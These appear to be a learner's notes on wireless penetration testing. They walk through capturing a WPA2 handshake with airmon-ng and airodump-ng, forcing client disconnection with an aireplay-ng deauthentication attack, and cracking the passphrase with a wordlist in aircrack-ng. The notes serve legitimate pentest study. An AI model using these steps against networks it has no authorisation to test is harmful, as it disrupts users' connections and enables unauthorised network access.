# Wireless Penetration Testing

What is a wireless pentest?

The assessment of a wireless network. There can be two types:

![image.png](Wireless%20Penetration%20Testing/image.png)

- WPA2 PSK: this is the normal configuration we usually use on our houses, with a password.
- WPA2 Enterprise: That will use radios or some sort of credentials to access the network. That is seem in more advance environments.

When we are on site we can performed some activities:

1. Evaluate the strength of the PSK by trying to crack it and see how strong or not the password is. 
2. Look at nearby networks: why are X, Y signals are being broadcast? Are there rogue devices on the network? 
3. Assessing the guest network by checking its passwords and to see if it creates a separation of the networks. 
4. Checking network access.

Tools Being Used: 

- Wireless Card: beefy card used to inject and listen to packages.
- Router
- Laptop

![image.png](Wireless%20Penetration%20Testing/image%201.png)

# **WPA PS2 Exploit Walkthrough**

First setup the Wireless Card on Kali Linux

![image.png](Wireless%20Penetration%20Testing/image%202.png)

Now we need to check that it is truly connected, going to a terminal and type iwconfig:

![image.png](Wireless%20Penetration%20Testing/image%203.png)

Now we can start our attack by placing the card in monitor mode. This lets the card perform monitoring of traffic. Now we are going to use the following:

```bash
airmon-ng check kill
```

This will allow us to check for any processes that is running and kill them so that it will let us what we want to do.

![image.png](Wireless%20Penetration%20Testing/image%204.png)

Now we can run the following code:

```bash
airmon-ng start wlan0
```

![image.png](Wireless%20Penetration%20Testing/image%205.png)

Now it will change from wlan0 to wlan0mon from monitor.

![image.png](Wireless%20Penetration%20Testing/image%206.png)

Now we need to check for the wireless network we want to attack. Now we are going to scan and search for the specifical network we want to attack using the following code:

```bash
airodump-ng wlan0mon
```

![image.png](Wireless%20Penetration%20Testing/image%207.png)

PWR shows how close the signal is. Beacon and data shows the traffic from the devices and if they are connected to the internet. 

In this example we are attacking the following network:

![image.png](Wireless%20Penetration%20Testing/image%208.png)

Now we want to narrow down more our search with the following code:

```bash
airodump-ng -c 6 --bssid 50:C7:BF:8A:00:73 -w capture wlan0mon
```

![image.png](Wireless%20Penetration%20Testing/image%209.png)

We are waiting for the code to be able to generate a 4 way handshake. We can speed this process by doing a deauth attack, what this does is to disconnect someone from the network. So in a new terminal:

```bash
aireplay-ng -0 1 -a 50:C7:BF:8A:00:73 -c 3C:F0:11:22:DB:E3 wlan0mon
```

The deauth might be needed to run multiple times. 

![image.png](Wireless%20Penetration%20Testing/image%2010.png)

Do not deauth the same client over and over.

Now we have the handshake saved it will appear in a .cap file that we will try to crack. 

We can also use hashcat to crack the password.

```bash
aircrack-ng -w wordlist.txt -b 50:C7:BF:8A:00:73 capture-02.cap
```

![image.png](Wireless%20Penetration%20Testing/image%2011.png)